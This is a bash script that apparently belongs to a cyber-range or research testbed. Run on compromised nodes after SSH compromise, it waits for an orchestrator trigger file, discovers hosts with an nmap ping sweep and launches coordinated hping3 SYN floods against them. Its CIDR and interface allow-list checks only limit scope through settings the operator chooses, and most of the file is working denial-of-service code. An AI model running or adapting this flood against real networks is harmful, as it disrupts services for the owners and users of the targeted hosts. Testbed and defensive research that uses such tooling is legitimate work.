#!/bin/bash
# Hping3 DDoS Attack Script
# Runs ON THE COMPROMISED NODE after SSH compromise
# Synchronized: waits for trigger file /tmp/.hping3_start to be created by orchestrator
#
# Usage: hping3_attack.sh <TARGETS> <ATTACK_START> <ATTACK_STOP>
#   TARGETS       = comma-separated IPs or CIDRs to flood
#   ATTACK_START  = T+seconds when attack starts  (default: 60)
#   ATTACK_STOP   = T+seconds when attack stops    (default: 120)
#
# Or via env vars:
#   export TARGET_IP=... ATTACK_START=... ATTACK_STOP=...
#   export ATTACK_RECURSIVE=1
#   export ATTACK_ALLOWED_INTERFACES=net1
#   export ATTACK_ALLOWED_CIDRS=192.168.100.0/24

TARGET_SPEC="${1:-${TARGET_IP:-}}"
ATTACK_START="${2:-${ATTACK_START:-60}}"
ATTACK_STOP="${3:-${ATTACK_STOP:-120}}"
ATTACK_RECURSIVE="${ATTACK_RECURSIVE:-0}"
ATTACK_ALLOWED_INTERFACES="${ATTACK_ALLOWED_INTERFACES:-${MENTORED_EXP_IFNAME:-}}"
ATTACK_ALLOWED_CIDRS="${ATTACK_ALLOWED_CIDRS:-}"
ATTACK_PORT="${ATTACK_PORT:-80}"

die() {
    echo "[-] ERROR: $*" >&2
    exit 1
}

contains_csv() {
    local needle="$1"
    local item
    IFS=',' read -ra items <<< "$2"
    for item in "${items[@]}"; do
        [[ "$item" == "$needle" ]] && return 0
    done
    return 1
}

[[ "$ATTACK_RECURSIVE" == "0" || "$ATTACK_RECURSIVE" == "1" ]] ||
    die "ATTACK_RECURSIVE must be 0 or 1"
[[ "$ATTACK_START" =~ ^[0-9]+$ && "$ATTACK_STOP" =~ ^[0-9]+$ ]] ||
    die "attack times must be non-negative integers"
(( ATTACK_STOP > ATTACK_START )) || die "ATTACK_STOP must be greater than ATTACK_START"
[[ "$ATTACK_PORT" =~ ^[0-9]+$ && "$ATTACK_PORT" -ge 1 && "$ATTACK_PORT" -le 65535 ]] ||
    die "ATTACK_PORT must be between 1 and 65535"
[[ -n "$TARGET_SPEC" ]] || die "TARGET_IP is not set (neither as argument nor env var)"
[[ -n "$ATTACK_ALLOWED_INTERFACES" ]] ||
    die "ATTACK_ALLOWED_INTERFACES must name at least one interface"
[[ -n "$ATTACK_ALLOWED_CIDRS" ]] ||
    die "ATTACK_ALLOWED_CIDRS must name at least one approved CIDR"

TARGET_OUTPUT=$(python3 - "$TARGET_SPEC" "$ATTACK_ALLOWED_CIDRS" "$ATTACK_RECURSIVE" <<'PY'
import ipaddress
import sys

spec, allowed_spec, recursive = sys.argv[1:]
recursive = recursive == "1"
try:
    allowed = [ipaddress.ip_network(item.strip(), strict=False)
               for item in allowed_spec.split(",") if item.strip()]
except ValueError as exc:
    raise SystemExit(f"invalid ATTACK_ALLOWED_CIDRS: {exc}")

if not allowed:
    raise SystemExit("ATTACK_ALLOWED_CIDRS must not be empty")

for item in spec.split(","):
    item = item.strip()
    if not item:
        continue
    try:
        network = ipaddress.ip_network(item, strict=False)
    except ValueError as exc:
        raise SystemExit(f"invalid target '{item}': {exc}")
    if not any(network.subnet_of(allowed_network)
               for allowed_network in allowed
               if network.version == allowed_network.version):
        raise SystemExit(f"target '{item}' is outside ATTACK_ALLOWED_CIDRS")
    if network.prefixlen == network.max_prefixlen:
        print(network.network_address)
    elif recursive:
        # Expand only explicitly approved CIDRs. nmap performs host discovery
        # below, avoiding broadcast/network addresses and unreachable hosts.
        print(f"CIDR:{network}")
    else:
        raise SystemExit(f"target '{item}' is a CIDR; set ATTACK_RECURSIVE=1 to expand it")
PY
) || exit 1
mapfile -t TARGETS <<< "$TARGET_OUTPUT"

DISCOVERY_TARGETS=()
for target in "${TARGETS[@]}"; do
    if [[ "$target" == CIDR:* ]]; then
        DISCOVERY_TARGETS+=("${target#CIDR:}")
    else
        DISCOVERY_TARGETS+=("$target")
    fi
done

EXPANDED_TARGETS=()
for target in "${DISCOVERY_TARGETS[@]}"; do
    if [[ "$target" == */* ]]; then
        for iface in ${ATTACK_ALLOWED_INTERFACES//,/ }; do
            while read -r discovered; do
                [[ -n "$discovered" ]] && EXPANDED_TARGETS+=("$discovered")
            done < <(nmap -sn -n -e "$iface" "$target" 2>/dev/null |
                awk '/Nmap scan report for / { print $NF }')
        done
    else
        EXPANDED_TARGETS+=("$target")
    fi
done

declare -A SEEN_TARGETS=()
UNIQUE_TARGETS=()
for target in "${EXPANDED_TARGETS[@]}"; do
    if [[ -z "${SEEN_TARGETS[$target]:-}" ]]; then
        SEEN_TARGETS["$target"]=1
        UNIQUE_TARGETS+=("$target")
    fi
done
TARGETS=("${UNIQUE_TARGETS[@]}")
[[ "${#TARGETS[@]}" -gt 0 ]] || die "no approved targets were discovered"

for target in "${TARGETS[@]}"; do
    route_interface=$(ip route get "$target" 2>/dev/null |
        awk '{for (i=1; i<=NF; i++) if ($i == "dev") { print $(i+1); exit }}')
    contains_csv "$route_interface" "$ATTACK_ALLOWED_INTERFACES" ||
        die "route to $target uses unapproved interface '${route_interface:-unknown}'"
done

echo "[*] Hping3 Synchronized DDoS - Compromised Node"
echo "[*] Targets: ${TARGETS[*]}"
echo "[*] Allowed interfaces: $ATTACK_ALLOWED_INTERFACES"
echo "[*] Allowed CIDRs: $ATTACK_ALLOWED_CIDRS"
echo "[*] Recursive target expansion: $ATTACK_RECURSIVE"
echo "[*] Attack window: T+${ATTACK_START}s to T+${ATTACK_STOP}s"
echo "[*] Waiting for orchestrator trigger signal..."

# Wait for trigger file from orchestrator (sync point)
while [ ! -f /tmp/.hping3_start ]; do
    sleep 0.1
done
echo "[*] Trigger received at T+${ATTACK_START}s: $(date)"

# Launch one bounded hping3 process per approved target.
for target in "${TARGETS[@]}"; do
    route_interface=$(ip route get "$target" 2>/dev/null |
        awk '{for (i=1; i<=NF; i++) if ($i == "dev") { print $(i+1); exit }}')
    hping3 --flood --interface "$route_interface" --destport "$ATTACK_PORT" \
        -d 1024 -S "$target" &
    echo "$!" >> /tmp/hping3.pids
done
echo "[*] hping3 started for ${#TARGETS[@]} target(s)"

# Wait until stop time
sleep $((ATTACK_STOP - ATTACK_START))
echo "[*] Stop time reached at T+${ATTACK_STOP}s: $(date)"

# Kill hping3 processes
while read -r hping_pid; do
    kill "$hping_pid" 2>/dev/null
    wait "$hping_pid" 2>/dev/null
done < /tmp/hping3.pids
rm -f /tmp/hping3.pids
echo "[*] hping3 stopped. Attack complete on $(hostname)."

# Record evidence
echo "Hping3 attack executed on $(hostname) for ${#TARGETS[@]} target(s) at $(date)" \
    >> /var/log/hping3_attack.log
